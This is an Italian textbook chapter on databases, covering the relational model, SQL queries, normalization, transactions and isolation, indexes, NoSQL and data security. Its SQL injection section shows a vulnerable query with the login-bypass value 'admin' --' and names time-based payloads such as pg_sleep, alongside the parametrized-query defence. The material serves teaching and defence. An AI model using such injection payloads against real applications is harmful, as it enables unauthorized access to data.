<p class="lead">Quasi ogni applicazione esiste per gestire dati: i conti di una banca, le cartelle cliniche di un ospedale, i voti di una scuola, il catalogo di un negozio, i registri di un SOC. Le basi di dati sono i sistemi che conservano questi dati in modo persistente, coerente e sicuro, e permettono a migliaia di utenti di interrogarli e modificarli insieme. Questo capitolo presenta il modello relazionale e il linguaggio SQL, che da cinquant'anni ne sono il fondamento; la progettazione di uno schema; le transazioni e la concorrenza; gli indici e le prestazioni; i database NoSQL; e la sicurezza dei dati, dall'iniezione SQL ai privilegi e alla cifratura, perché il database è quasi sempre il bersaglio finale di un attacco.</p>

!!! obiettivi "Obiettivi del capitolo"
    Al termine del capitolo saprai:

    - descrivere il modello relazionale: relazioni, attributi, chiavi e vincoli di integrità;
    - definire uno schema in SQL e interrogarlo con selezioni, join, raggruppamenti, sottoquery, CTE e funzioni finestra;
    - gestire correttamente il valore `NULL` e la logica a tre valori;
    - progettare un database dal modello entità-relazione e normalizzarlo fino alla forma normale di Boyce-Codd;
    - spiegare le proprietà ACID, i livelli di isolamento, le anomalie della concorrenza e il controllo MVCC;
    - usare gli indici e leggere un piano di esecuzione;
    - scegliere tra database relazionali e NoSQL in base al problema;
    - prevenire l'iniezione SQL e proteggere i dati con privilegi, cifratura, backup e audit.

## Il modello relazionale

### Dai file ai DBMS

Fino agli anni Sessanta i programmi gestivano i propri dati in file, ciascuno con un formato proprio: gli stessi dati erano duplicati in archivi diversi, spesso incoerenti, e ogni nuova domanda richiedeva un nuovo programma. Nacquero allora i **DBMS** (*Database Management System*), sistemi che separano i dati dai programmi e ne curano la memorizzazione, l'accesso concorrente, l'integrità, la sicurezza e il ripristino dopo un guasto. I primi DBMS erano gerarchici (IMS di IBM, sviluppato per il programma Apollo) o reticolari, e per interrogarli bisognava sapere come i dati erano collegati fisicamente.

Nel 1970 **Edgar F. Codd**, ricercatore di IBM, pubblicò l'articolo "A Relational Model of Data for Large Shared Data Banks", che proponeva di rappresentare i dati come **relazioni** matematiche (capitolo 3) e di interrogarli con un linguaggio dichiarativo, che descrive *che cosa* si vuole ottenere e non *come* trovarlo. Dal lavoro di Codd nacquero il prototipo System R di IBM, con il linguaggio SEQUEL poi rinominato **SQL**, e i primi prodotti commerciali, tra cui Oracle (1979). SQL è standardizzato da ANSI e ISO dal 1986, con revisioni periodiche fino a SQL:2023, e i DBMS relazionali più diffusi sono oggi **PostgreSQL**, **MySQL** e **MariaDB**, **SQLite**, **Microsoft SQL Server** e **Oracle Database**. SQLite, una libreria in C che memorizza l'intero database in un file, è probabilmente il software più installato al mondo: è presente in ogni telefono, browser e sistema operativo.

### Relazioni, chiavi e vincoli

Nel modello relazionale i dati sono organizzati in **tabelle** (relazioni), ciascuna con un insieme di **colonne** (attributi) dal nome e dal tipo definiti, e un insieme di **righe** (tuple) che rappresentano singoli fatti. L'ordine delle righe e delle colonne non ha significato, e non possono esistere due righe identiche.

- Una **superchiave** è un insieme di colonne che identifica univocamente ogni riga; una **chiave candidata** è una superchiave minima; la **chiave primaria** è la chiave candidata scelta per identificare le righe, e non può contenere valori nulli. Spesso si usa una **chiave surrogata**, un numero o un UUID senza significato, generato dal sistema.
- Una **chiave esterna** è una colonna che fa riferimento alla chiave primaria di un'altra tabella, e realizza i collegamenti tra i dati. Il DBMS garantisce l'**integrità referenziale**: non si può inserire un voto per uno studente inesistente, e la cancellazione di uno studente con dei voti viene rifiutata o propagata, secondo l'opzione `ON DELETE` scelta.
- I **vincoli** `NOT NULL`, `UNIQUE` e `CHECK` esprimono altre regole sui dati, verificate dal DBMS a ogni modifica: un voto deve essere tra 1 e 10, un'email non può essere usata due volte.

Mettere le regole nel database, e non solo nel codice dell'applicazione, è una forma di difesa in profondità: i dati restano coerenti anche se un programma ha un errore, se vengono modificati da un altro programma o da un amministratore con uno strumento manuale.

<figure>
<img src="fig/c19_schema.svg" alt="">
<figcaption>Figura – Lo schema di esempio del capitolo: le tabelle delle classi, degli studenti, delle materie e dei voti, con le chiavi primarie (PK) e le chiavi esterne (FK) che le collegano. Ogni voto si riferisce a uno studente e a una materia; ogni studente appartiene al più a una classe.</figcaption>
</figure>

## Il linguaggio SQL

### Definire lo schema

SQL comprende più sottolinguaggi: il **DDL** (*Data Definition Language*) per definire lo schema, il **DML** (*Data Manipulation Language*) per inserire, modificare, cancellare e interrogare i dati, e il **DCL** (*Data Control Language*) per i permessi. Lo schema dell'esempio, usato in tutto il capitolo, si crea così:

```sql
CREATE TABLE classi (
    id        INTEGER PRIMARY KEY,
    nome      VARCHAR(10) NOT NULL UNIQUE,            -- es. '5A'
    indirizzo VARCHAR(40) NOT NULL
);

CREATE TABLE studenti (
    id        INTEGER PRIMARY KEY,
    cognome   VARCHAR(40) NOT NULL,
    nome      VARCHAR(40) NOT NULL,
    nascita   DATE NOT NULL,
    email     VARCHAR(80) UNIQUE,                     -- può mancare (NULL)
    classe_id INTEGER REFERENCES classi(id)           -- chiave esterna
);

CREATE TABLE materie (
    id   INTEGER PRIMARY KEY,
    nome VARCHAR(40) NOT NULL UNIQUE
);

CREATE TABLE voti (
    id          INTEGER PRIMARY KEY,
    studente_id INTEGER NOT NULL REFERENCES studenti(id) ON DELETE CASCADE,
    materia_id  INTEGER NOT NULL REFERENCES materie(id),
    data        DATE NOT NULL,
    valore      NUMERIC(3,1) NOT NULL CHECK (valore BETWEEN 1 AND 10)
);
```

I dati si inseriscono con `INSERT INTO studenti VALUES (…)`, si modificano con `UPDATE studenti SET email = … WHERE id = 2` e si cancellano con `DELETE FROM voti WHERE …`. Un `UPDATE` o un `DELETE` senza `WHERE` agisce su *tutte* le righe della tabella: un errore classico, che in produzione si previene lavorando dentro una transazione e controllando il numero di righe coinvolte prima di confermarla. Lo schema evolve con `ALTER TABLE`, e nei progetti reali le modifiche si gestiscono con **migrazioni** versionate (Flyway, Liquibase, Alembic, le migrazioni di Laravel o di Entity Framework), applicate in ordine e registrate nel database stesso.

### Interrogare i dati

L'istruzione `SELECT` è il cuore di SQL. La sua forma generale è:

```sql
SELECT colonne o espressioni           -- 5. che cosa restituire
FROM tabelle e join                    -- 1. da dove
WHERE condizioni sulle righe           -- 2. quali righe
GROUP BY colonne di raggruppamento     -- 3. come raggrupparle
HAVING condizioni sui gruppi           -- 4. quali gruppi
ORDER BY ordinamento                   -- 6. in che ordine
LIMIT numero;                          -- 7. quante
```

I numeri nei commenti indicano l'ordine *logico* di valutazione, diverso da quello di scrittura: per questo un alias definito nel `SELECT` non si può usare nel `WHERE`. La **selezione** filtra le righe con condizioni che combinano confronti, `AND`, `OR`, `NOT`, `BETWEEN`, `IN` e `LIKE` (con i caratteri jolly `%` e `_`); la **proiezione** sceglie le colonne; `DISTINCT` elimina i duplicati.

### Le giunzioni

Le **giunzioni** (*join*) combinano le righe di più tabelle in base a una condizione, di solito l'uguaglianza tra una chiave esterna e la chiave primaria a cui fa riferimento. La giunzione **interna** (`JOIN` o `INNER JOIN`) restituisce solo le combinazioni che soddisfano la condizione; la giunzione **esterna sinistra** (`LEFT JOIN`) restituisce anche le righe della tabella di sinistra senza corrispondenza, completate con `NULL`; esistono anche la destra, la completa (`FULL`) e il prodotto cartesiano (`CROSS JOIN`).

```sql
-- i voti insufficienti, con il nome dello studente e della materia
SELECT s.cognome, m.nome AS materia, v.valore
FROM voti v
JOIN studenti s ON s.id = v.studente_id
JOIN materie  m ON m.id = v.materia_id
WHERE v.valore < 6
ORDER BY v.valore;
--  cognome |    materia     | valore
--  Neri    | Sistemi e reti |    4.0
--  Bianchi | Sistemi e reti |    5.5

-- quanti studenti ha ogni classe, comprese quelle vuote
SELECT c.nome AS classe, COUNT(s.id) AS iscritti
FROM classi c
LEFT JOIN studenti s ON s.classe_id = c.id
GROUP BY c.nome
ORDER BY c.nome;
--  4A | 0      5A | 2      5B | 2
```

<figure>
<img src="fig/c19_join.svg" alt="">
<figcaption>Figura – Giunzione interna ed esterna tra classi e studenti: la giunzione interna esclude la classe 4A, che non ha studenti, e la studentessa senza classe; la giunzione esterna sinistra conserva tutte le classi, completando con NULL le colonne mancanti.</figcaption>
</figure>

### Raggruppamenti e funzioni di aggregazione

Le **funzioni di aggregazione** `COUNT`, `SUM`, `AVG`, `MIN` e `MAX` calcolano un valore su un insieme di righe; con `GROUP BY` lo calcolano per ogni gruppo di righe con gli stessi valori delle colonne indicate. `HAVING` filtra i gruppi dopo l'aggregazione, mentre `WHERE` filtra le righe prima. Nel `SELECT` di una query raggruppata possono comparire solo le colonne di raggruppamento e le funzioni di aggregazione.

```sql
SELECT s.cognome, ROUND(AVG(v.valore), 2) AS media, COUNT(*) AS voti
FROM studenti s
JOIN voti v ON v.studente_id = s.id
GROUP BY s.id, s.cognome
HAVING AVG(v.valore) >= 6
ORDER BY media DESC;
--  Verdi   | 8.75 | 2
--  Rossi   | 8.17 | 3
--  Bianchi | 6.17 | 3
```

### Il valore NULL

`NULL` rappresenta un valore **mancante o sconosciuto**, non lo zero né la stringa vuota, e introduce in SQL una **logica a tre valori**: un confronto con `NULL` non è né vero né falso, ma *sconosciuto* (`UNKNOWN`), e il `WHERE` scarta le righe per cui la condizione non è vera. Per questo `email = NULL` non trova mai nulla, e si deve scrivere `email IS NULL`. Le funzioni di aggregazione ignorano i `NULL`: `COUNT(*)` conta le righe, `COUNT(email)` solo quelle con l'email; `AVG` calcola la media dei soli valori presenti. La funzione `COALESCE(email, 'non indicata')` sostituisce un `NULL` con un valore predefinito.

La trappola più insidiosa riguarda `NOT IN` con una sottoquery: se la sottoquery restituisce anche un solo `NULL`, `x NOT IN (…)` non è mai vero, e la query restituisce un insieme vuoto senza errori. Con le sottoquery si preferisce `NOT EXISTS`, che non ha questo problema.

### Sottoquery, CTE e funzioni finestra

Una **sottoquery** è una query dentro un'altra: può restituire un singolo valore, un elenco da usare con `IN` ed `EXISTS`, o una tabella da usare nel `FROM`. Le **CTE** (*Common Table Expressions*), introdotte con `WITH`, danno un nome a una sottoquery e rendono leggibili le query complesse; le CTE **ricorsive** permettono di visitare gerarchie e grafi, come l'organigramma di un'azienda o le dipendenze di un pacchetto.

Le **funzioni finestra** (*window functions*) calcolano un valore per ogni riga a partire da un gruppo di righe correlate, senza collassarle in una sola come fa `GROUP BY`: classifiche (`RANK`, `ROW_NUMBER`), totali progressivi (`SUM(…) OVER (ORDER BY data)`), confronti con la riga precedente (`LAG`), medie mobili. Sono tra gli strumenti più potenti dell'SQL moderno, indispensabili nelle analisi dei dati (capitolo 23) e dei registri di sicurezza.

```sql
WITH medie AS (                     -- media di ogni studente
    SELECT s.classe_id, s.cognome, AVG(v.valore) AS media
    FROM studenti s JOIN voti v ON v.studente_id = s.id
    GROUP BY s.classe_id, s.id, s.cognome
)
SELECT c.nome AS classe, cognome, ROUND(media, 2) AS media,
       RANK() OVER (PARTITION BY classe_id ORDER BY media DESC) AS posizione
FROM medie JOIN classi c ON c.id = medie.classe_id
ORDER BY classe, posizione;
--  5A | Rossi   | 8.17 | 1
--  5A | Bianchi | 6.17 | 2
--  5B | Verdi   | 8.75 | 1
--  5B | Neri    | 5.00 | 2
```

## Progettare una base di dati

### Il modello entità-relazione

Uno schema non si scrive partendo dalle tabelle, ma dall'analisi della realtà da rappresentare. Lo strumento classico è il **modello entità-relazione** (E-R), proposto da Peter Chen nel 1976, che descrive il dominio con tre concetti: le **entità**, classi di oggetti con esistenza autonoma (studente, materia, libro); gli **attributi**, le loro proprietà; e le **associazioni** (o relazioni) tra entità, ciascuna con una **cardinalità** che dice quante istanze di un'entità possono essere collegate a un'istanza dell'altra.

- Uno a uno (1:1): ogni studente ha al più un badge, ogni badge appartiene a un solo studente.
- Uno a molti (1:N): una classe ha molti studenti, uno studente appartiene a una sola classe.
- Molti a molti (N:M): uno studente frequenta molte materie, una materia è frequentata da molti studenti.

La **traduzione** nel modello relazionale segue regole precise: ogni entità diventa una tabella; un'associazione 1:N diventa una chiave esterna nella tabella dal lato "molti" (`studenti.classe_id`); un'associazione N:M diventa una **tabella di collegamento** con le chiavi delle due entità, ed eventualmente gli attributi dell'associazione stessa. Nello schema del capitolo la tabella `voti` è proprio questo: collega studenti e materie, con la data e il valore come attributi.

<figure>
<img src="fig/c19_er.svg" alt="">
<figcaption>Figura – Il diagramma entità-relazione della scuola e la sua traduzione: l'associazione uno a molti tra classe e studente diventa una chiave esterna, quella molti a molti tra studente e materia diventa la tabella dei voti, con i propri attributi.</figcaption>
</figure>

### La normalizzazione

Uno schema mal progettato contiene **ridondanze**, che causano **anomalie**: se in una sola tabella si memorizzano voto, studente e indirizzo della sua classe, l'indirizzo è ripetuto in ogni voto (spreco), cambiarlo richiede di aggiornare molte righe e dimenticarne una crea un'incoerenza (anomalia di aggiornamento), non si può registrare una classe senza voti (anomalia di inserimento), e cancellare l'ultimo voto fa perdere le informazioni sulla classe (anomalia di cancellazione).

La **normalizzazione** elimina queste ridondanze scomponendo le tabelle in base alle **dipendenze funzionali**: si dice che A determina B (A → B) se a ogni valore di A corrisponde un solo valore di B. Le forme normali principali sono:

- **prima forma normale** (1NF): ogni colonna contiene valori atomici, senza elenchi o gruppi ripetuti (non una colonna `telefoni` con più numeri separati da virgole);
- **seconda forma normale** (2NF): in 1NF, e ogni colonna non chiave dipende dall'intera chiave primaria e non da una sua parte;
- **terza forma normale** (3NF): in 2NF, e nessuna colonna non chiave dipende da un'altra colonna non chiave (niente dipendenze transitive come voto → studente → classe → indirizzo);
- **forma normale di Boyce-Codd** (BCNF): per ogni dipendenza non banale A → B, A è una superchiave.

| Tabella non normalizzata | Problema | Scomposizione |
|---|---|---|
| `voti(studente, cognome, classe, indirizzo, materia, data, valore)` | cognome, classe e indirizzo ripetuti in ogni voto | `studenti(id, cognome, classe_id)`, `classi(id, nome, indirizzo)`, `voti(studente_id, materia_id, data, valore)` |

Nella pratica si normalizza almeno fino alla 3NF, e si **denormalizza** consapevolmente solo dove le misure lo giustificano, per esempio memorizzando un totale calcolato per evitare un'aggregazione costosa a ogni lettura, accettando di doverlo mantenere coerente. I database analitici (*data warehouse*) usano invece schemi intenzionalmente denormalizzati, a stella, ottimizzati per le letture (capitolo 23).

Nella pratica la normalizzazione si verifica con poche domande da porsi per ogni tabella: ogni colonna descrive davvero l'entità identificata dalla chiave, tutta la chiave e nient'altro che la chiave? Lo stesso fatto è memorizzato in un solo posto? Se un'informazione cambia, quante righe devo modificare? Quando la risposta all'ultima domanda è "più di una", c'è quasi sempre una tabella da scomporre.

## Transazioni e concorrenza

### Le proprietà ACID

Una **transazione** è una sequenza di operazioni che il DBMS tratta come un'unità indivisibile. L'esempio classico è un bonifico: togliere 100 euro da un conto e aggiungerli a un altro devono avvenire entrambi o nessuno dei due. Le transazioni dei DBMS relazionali garantiscono quattro proprietà, riassunte nell'acronimo **ACID**:

- **atomicità**: o tutte le operazioni hanno effetto, o nessuna (`COMMIT` le conferma, `ROLLBACK` le annulla, e un guasto a metà equivale a un annullamento);
- **consistenza**: la transazione porta il database da uno stato che rispetta tutti i vincoli a un altro che li rispetta;
- **isolamento**: le transazioni concorrenti non vedono gli stati intermedi l'una dell'altra, nei limiti del livello di isolamento scelto;
- **durabilità**: una volta confermata, una transazione sopravvive a qualsiasi guasto successivo, anche a un'interruzione di corrente.

La durabilità si ottiene con il **registro delle transazioni** (*write-ahead log*): prima di modificare i dati, il DBMS scrive la modifica in un registro sequenziale e lo forza sul disco; dopo un guasto, il registro permette di rifare le transazioni confermate e annullare quelle incomplete. Lo stesso registro alimenta la **replica** verso altri server e il ripristino a un istante qualsiasi (*point-in-time recovery*).

```sql
BEGIN;
UPDATE conti SET saldo = saldo - 100 WHERE id = 1 AND saldo >= 100;
-- se la riga non è stata aggiornata (saldo insufficiente), l'applicazione
-- esegue ROLLBACK; altrimenti prosegue
UPDATE conti SET saldo = saldo + 100 WHERE id = 2;
INSERT INTO movimenti (da, a, importo) VALUES (1, 2, 100);
COMMIT;
```

### Livelli di isolamento e anomalie

L'isolamento perfetto, in cui le transazioni concorrenti danno lo stesso risultato che darebbero eseguite una dopo l'altra in qualche ordine, si chiama **serializzabilità**. Garantirla ha un costo, e lo standard SQL definisce quattro **livelli di isolamento**, ciascuno dei quali ammette alcune **anomalie**.

| Livello | Lettura sporca | Lettura non ripetibile | Lettura fantasma | Note |
|---|---|---|---|---|
| Read Uncommitted | possibile | possibile | possibile | raramente usato |
| Read Committed | no | possibile | possibile | predefinito in PostgreSQL, Oracle, SQL Server |
| Repeatable Read | no | no | possibile (no in PostgreSQL) | predefinito in MySQL InnoDB |
| Serializable | no | no | no | può annullare transazioni in conflitto |

Una **lettura sporca** vede dati scritti da una transazione non ancora confermata, che potrebbe essere annullata; una **lettura non ripetibile** rilegge una riga e la trova cambiata da un'altra transazione confermata nel frattempo; una **lettura fantasma** ripete una query e trova righe nuove. A queste si aggiunge l'**aggiornamento perso**: due transazioni leggono lo stesso saldo, calcolano ciascuna il nuovo valore e lo scrivono, e una delle due modifiche scompare. Il laboratorio del capitolo lo riproduce con PostgreSQL e mostra tre modi per evitarlo: l'aggiornamento atomico nel database (`SET saldo = saldo - 100`), il blocco esplicito della riga con `SELECT … FOR UPDATE`, e il livello `SERIALIZABLE`, che rileva il conflitto e annulla una delle transazioni, che l'applicazione deve ripetere.

!!! sicurezza "Le race condition come vulnerabilità"
    Gli errori di concorrenza non sono solo difetti, ma vulnerabilità sfruttabili. Inviando in parallelo decine di richieste identiche, un attaccante può usare più volte un buono sconto monouso, prelevare più del saldo disponibile o superare un limite di tentativi, se l'applicazione controlla e poi aggiorna in due passi separati. Nel 2015 un ricercatore mostrò in questo modo di poter trasferire denaro "creato dal nulla" su un sistema di carte regalo di una nota catena; dal 2023 la tecnica del *single-packet attack*, che fa arrivare al server venti o trenta richieste nello stesso pacchetto TCP, ha reso questi attacchi molto più affidabili. La difesa è lasciare al database il controllo atomico, con vincoli, aggiornamenti condizionali e blocchi.

### MVCC e blocchi

I DBMS realizzano l'isolamento in due modi, spesso combinati. Con i **blocchi** (*lock*) una transazione che legge o scrive una riga la blocca, e le altre devono attendere: è semplice, ma riduce la concorrenza e può causare **stalli** (*deadlock*), in cui due transazioni attendono ciascuna un blocco tenuto dall'altra; il DBMS li rileva e annulla una delle due. Con il **controllo multiversione** (MVCC), usato da PostgreSQL, Oracle e MySQL InnoDB, ogni modifica crea una nuova versione della riga invece di sovrascriverla, e ogni transazione legge le versioni valide all'istante del proprio inizio (o della propria istruzione): i lettori non bloccano mai gli scrittori e viceversa. Le versioni vecchie, non più visibili a nessuna transazione, vengono eliminate in seguito da un processo di pulizia (il `VACUUM` di PostgreSQL).

## Indici e prestazioni

### Gli indici

Senza un aiuto, per trovare le righe che soddisfano una condizione il DBMS deve leggere l'intera tabella (*sequential scan*), un costo proporzionale al numero di righe. Un **indice** è una struttura dati ausiliaria che permette di trovarle rapidamente, come l'indice analitico di un libro. Il tipo più comune è il **B+ albero** (capitolo 4): un albero bilanciato molto largo, in cui ogni nodo occupa una pagina del disco e contiene centinaia di chiavi, così che anche una tabella di un miliardo di righe richiede solo quattro o cinque letture per trovare un valore. Le foglie sono collegate in ordine, e l'indice serve anche per le ricerche su intervalli e per l'ordinamento.

<figure>
<img src="fig/c19_btree.svg" alt="">
<figcaption>Figura – Un indice B+ albero sulla colonna dei cognomi: i nodi interni guidano la ricerca, le foglie contengono le chiavi in ordine con i riferimenti alle righe della tabella e sono collegate tra loro per le ricerche su intervalli.</figcaption>
</figure>

Gli indici hanno un costo: occupano spazio e rallentano inserimenti e modifiche, perché vanno aggiornati insieme alla tabella. Si creano quindi sulle colonne usate spesso nelle condizioni di ricerca e di giunzione, e sulle chiavi esterne. Un **indice composto** su più colonne (`(cognome, nome)`) serve alle condizioni sulla prima colonna o sulle prime colonne, non sulla sola seconda. Esistono altri tipi di indici per esigenze specifiche: hash per le sole uguaglianze, GIN per la ricerca nel testo e nei documenti JSON, GiST e R-tree per i dati geografici, indici parziali su un sottoinsieme delle righe.

### Il piano di esecuzione

SQL è dichiarativo: è l'**ottimizzatore** del DBMS a decidere come eseguire una query, scegliendo tra molti piani possibili (quale indice usare, in che ordine unire le tabelle, con quale algoritmo di giunzione) quello con il costo stimato minore, in base alle statistiche sulla distribuzione dei dati. Il comando `EXPLAIN` mostra il piano scelto, e `EXPLAIN ANALYZE` lo esegue riportando i tempi reali: è lo strumento principale per capire perché una query è lenta. Il laboratorio mostra come un indice riduca la ricerca in una tabella di un milione di righe da decine di millisecondi a una frazione di millisecondo.

Alcuni errori impediscono l'uso degli indici e sono tra le cause più comuni di lentezza: applicare una funzione alla colonna nella condizione (`WHERE LOWER(email) = …`, che richiede un indice sull'espressione), confrontare tipi diversi, cercare con `LIKE '%testo'` (che non può usare un B+ albero). Nelle applicazioni che usano un ORM, il problema più frequente è la **query N+1**: per mostrare cento studenti con la loro classe, il programma esegue una query per gli studenti e poi cento query, una per ciascuna classe, invece di una sola giunzione.

## Oltre il modello relazionale

### I database NoSQL

Dalla fine degli anni Duemila, le esigenze dei grandi servizi web (enormi volumi di dati, distribuzione su molti server, schemi che cambiano spesso) hanno portato alla diffusione dei database **NoSQL** (*not only SQL*), che rinunciano a una parte delle garanzie del modello relazionale in cambio di scalabilità orizzontale e flessibilità. Le famiglie principali sono quattro.

| Famiglia | Modello dei dati | Esempi | Usi tipici |
|---|---|---|---|
| chiave-valore | dizionario distribuito | Redis, Amazon DynamoDB, etcd | cache, sessioni, contatori, code |
| documenti | documenti JSON annidati | MongoDB, Couchbase, Firestore | cataloghi, profili, contenuti |
| colonne ampie | righe con colonne variabili, partizionate | Apache Cassandra, HBase, ScyllaDB | serie temporali, eventi, grandi volumi di scritture |
| grafi | nodi e archi con proprietà | Neo4j, Amazon Neptune | reti sociali, raccomandazioni, analisi dei percorsi di attacco |

Molti database NoSQL distribuiti scelgono, nei termini del teorema CAP (capitolo 10), la disponibilità e la tolleranza alle partizioni a scapito della consistenza immediata, offrendo una **consistenza finale** (*eventual consistency*): le repliche convergono allo stesso stato dopo un certo tempo. La distinzione si è però attenuata: PostgreSQL gestisce documenti JSON con indici e operatori dedicati, MongoDB supporta le transazioni ACID su più documenti, e i database *NewSQL* come CockroachDB, Google Spanner e YugabyteDB offrono SQL e transazioni serializzabili su cluster distribuiti. I database dei grafi hanno un posto particolare nella sicurezza: BloodHound usa Neo4j per trovare i percorsi di attacco in Active Directory (capitolo 35). Esistono infine i database specializzati per le **serie temporali** (InfluxDB, TimescaleDB), usati nel monitoraggio (capitolo 40), e i database **vettoriali**, che cercano i vettori più simili a uno dato e sono alla base delle applicazioni di intelligenza artificiale generativa (capitolo 24).

### ORM e accesso ai dati

I programmi accedono ai database con librerie che inviano le query e ne ricevono i risultati (JDBC in Java, ADO.NET in C#, PDO in PHP, psycopg e sqlite3 in Python) o con un **ORM** (*Object-Relational Mapping*), che mappa le tabelle su classi e le righe su oggetti: Hibernate e JPA, Entity Framework, SQLAlchemy e l'ORM di Django, Eloquent di Laravel, Prisma in TypeScript. Un ORM riduce il codice ripetitivo e produce query parametrizzate, ma nasconde il costo delle operazioni (la query N+1 è il problema tipico) e non esime dal conoscere SQL: le query complesse, le analisi e l'ottimizzazione richiedono di scrivere e leggere SQL direttamente.

## La sicurezza dei dati

### L'iniezione SQL

L'**iniezione SQL** si verifica quando un'applicazione costruisce una query concatenando dati forniti dall'utente: chi controlla i dati può cambiare la struttura della query. È nota dal 1998, quando fu descritta sulla rivista Phrack, ed è ancora tra le vulnerabilità più sfruttate: nel 2023 un'iniezione SQL nel software di trasferimento file MOVEit Transfer permise al gruppo criminale Cl0p di sottrarre dati a migliaia di organizzazioni e a decine di milioni di persone.

```python
# VULNERABILE: il dato diventa parte del codice SQL
query = f"SELECT * FROM utenti WHERE nome = '{nome}' AND password_hash = '{h}'"
# con nome = "admin' --" la query diventa:
#   SELECT * FROM utenti WHERE nome = 'admin' --' AND password_hash = '...'
# e il resto, controllo della password compreso, è un commento

# CORRETTO: query parametrizzata, il dato viaggia separato dal codice
cur.execute("SELECT * FROM utenti WHERE nome = %s", (nome,))
```

Le tecniche di sfruttamento sono molte. Con l'**UNION** l'attaccante aggiunge alla query una seconda `SELECT` che estrae dati da altre tabelle, mostrati nella pagina. Quando la pagina non mostra i risultati, l'iniezione **cieca** (*blind*) li ricava un bit alla volta: dalla differenza tra le risposte a condizioni vere e false (*boolean-based*) o dal tempo di risposta, inserendo una pausa condizionale come `pg_sleep(2)` (*time-based*). Strumenti come **sqlmap** automatizzano l'intero processo, dall'individuazione all'estrazione del database, e in alcune configurazioni all'esecuzione di comandi sul server (capitolo 32).

La difesa principale è unica e completa: le **query parametrizzate** (o *prepared statement*), in cui il testo della query e i dati sono inviati al DBMS separatamente, così che i dati non possano mai essere interpretati come codice. Le parti della query che non possono essere parametri, come il nome di una colonna di ordinamento scelto dall'utente, si scelgono da un **elenco di valori ammessi**, mai inserendo direttamente l'input. Le difese aggiuntive sono il minimo privilegio dell'utente del database, la validazione degli input e la gestione degli errori che non mostri all'utente i messaggi del DBMS, preziosi per l'attaccante.

### Privilegi, cifratura e controllo

L'applicazione dovrebbe collegarsi al database con un utente che ha **solo i privilegi necessari**: può leggere e scrivere le proprie tabelle, ma non crearne o cancellarne, non leggere quelle di altre applicazioni, non eseguire comandi del sistema. Con `GRANT` e `REVOKE` si assegnano i privilegi a utenti e ruoli; con le **viste** si espone solo una parte dei dati; con la **sicurezza a livello di riga** (*row-level security*, presente in PostgreSQL, SQL Server e Oracle) il DBMS stesso filtra le righe visibili a ogni utente, così che anche una query sbagliata dell'applicazione non possa leggere i dati di un altro cliente.

```sql
CREATE ROLE app_registro LOGIN PASSWORD '…';
GRANT SELECT, INSERT, UPDATE ON studenti, voti TO app_registro;
GRANT SELECT ON classi, materie TO app_registro;
-- nessun DELETE, nessun DDL, nessun accesso alle altre tabelle
```

I dati vanno protetti anche quando sono a riposo e in transito: connessioni al database sempre cifrate con TLS; cifratura dei file del database e dei backup (*Transparent Data Encryption* o cifratura del disco), che protegge da un disco o un backup rubati ma non da chi interroga il database con credenziali valide; cifratura a livello di colonna, o nell'applicazione, per i dati più sensibili come i numeri di documento, con le chiavi conservate fuori dal database; password solo come hash lenti (capitolo 18). Il GDPR impone inoltre di raccogliere solo i dati necessari, di conservarli solo per il tempo necessario e di poterli cancellare su richiesta (capitolo 38).

Infine, nessun sistema è al sicuro senza **backup** regolari, cifrati, conservati anche in una copia isolata e non modificabile (le campagne di ransomware cercano e cancellano per prime le copie raggiungibili) e, soprattutto, **verificati** con prove di ripristino periodiche: un backup mai ripristinato è solo una speranza. L'**audit** registra chi ha letto o modificato i dati sensibili, e gli allarmi su query anomale, come un'esportazione massiva in un orario insolito, sono spesso il primo segnale di un'intrusione (capitolo 33).

## !Riepilogo

- Un DBMS separa i dati dai programmi e ne garantisce persistenza, concorrenza, integrità, sicurezza e ripristino; il modello relazionale di Codd rappresenta i dati come tabelle interrogate in modo dichiarativo con SQL.
- Chiavi primarie, chiavi esterne e vincoli `NOT NULL`, `UNIQUE` e `CHECK` mantengono coerenti i dati anche quando le applicazioni sbagliano.
- `SELECT` combina selezione, proiezione, giunzioni interne ed esterne, raggruppamenti con `HAVING`, sottoquery, CTE e funzioni finestra; `NULL` introduce una logica a tre valori e richiede `IS NULL` e attenzione con `NOT IN`.
- La progettazione parte dal modello entità-relazione; la normalizzazione fino a 3NF o BCNF elimina ridondanze e anomalie.
- Le transazioni ACID si basano sul registro delle transazioni; i livelli di isolamento ammettono anomalie diverse, e l'aggiornamento perso si evita con aggiornamenti atomici, `SELECT … FOR UPDATE` o `SERIALIZABLE` con ripetizione. MVCC permette a lettori e scrittori di non bloccarsi.
- Gli indici B+ albero rendono logaritmica la ricerca; `EXPLAIN ANALYZE` mostra il piano scelto dall'ottimizzatore; funzioni sulle colonne e query N+1 sono cause tipiche di lentezza.
- I database NoSQL (chiave-valore, documenti, colonne, grafi) scambiano garanzie con scalabilità e flessibilità; i confini con i relazionali si stanno attenuando.
- L'iniezione SQL si previene con le query parametrizzate e gli elenchi di valori ammessi; minimo privilegio, sicurezza a livello di riga, cifratura, backup verificati e audit proteggono i dati.

## !Esercizi di teoria

<p class="esercizio"><span class="liv">◆</span> <b>1.</b> Che differenza c'è tra chiave candidata, chiave primaria e chiave esterna? Fai un esempio per ciascuna nello schema della scuola.</p>
<p class="esercizio"><span class="liv">◆</span> <b>2.</b> Perché conviene esprimere le regole sui dati con vincoli nel database e non solo nel codice dell'applicazione?</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>3.</b> Scrivi la query che elenca, per ogni materia, il numero di voti e la media, comprese le materie senza voti, ordinate per media decrescente.</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>4.</b> Che cosa restituiscono queste tre query sulla tabella <code>studenti</code> del capitolo, in cui due studenti non hanno email? Perché?</p>

```sql
SELECT COUNT(*) FROM studenti WHERE email = NULL;
SELECT COUNT(*) FROM studenti WHERE email IS NULL;
SELECT COUNT(email) FROM studenti;
```

<p class="esercizio"><span class="liv">◆◆</span> <b>5.</b> Che differenza c'è tra <code>WHERE</code> e <code>HAVING</code>? Scrivi una query che usi entrambi.</p>
<p class="esercizio"><span class="liv">◆◆◆</span> <b>6.</b> La query <code>SELECT * FROM studenti WHERE id NOT IN (SELECT studente_id FROM tutor)</code> restituisce un insieme vuoto, anche se ci sono studenti senza tutor. Che cosa può contenere la tabella <code>tutor</code>? Riscrivi la query in modo corretto.</p>
<p class="esercizio"><span class="liv">◆◆</span> <b>7.</b> Traduci in tabelle questo modello E-R: un libro ha uno o più autori e un autore può scrivere più libri; un libro appartiene a un solo editore; ogni copia fisica di un libro ha un codice di inventario e può essere prestata a uno studente alla volta.</p>
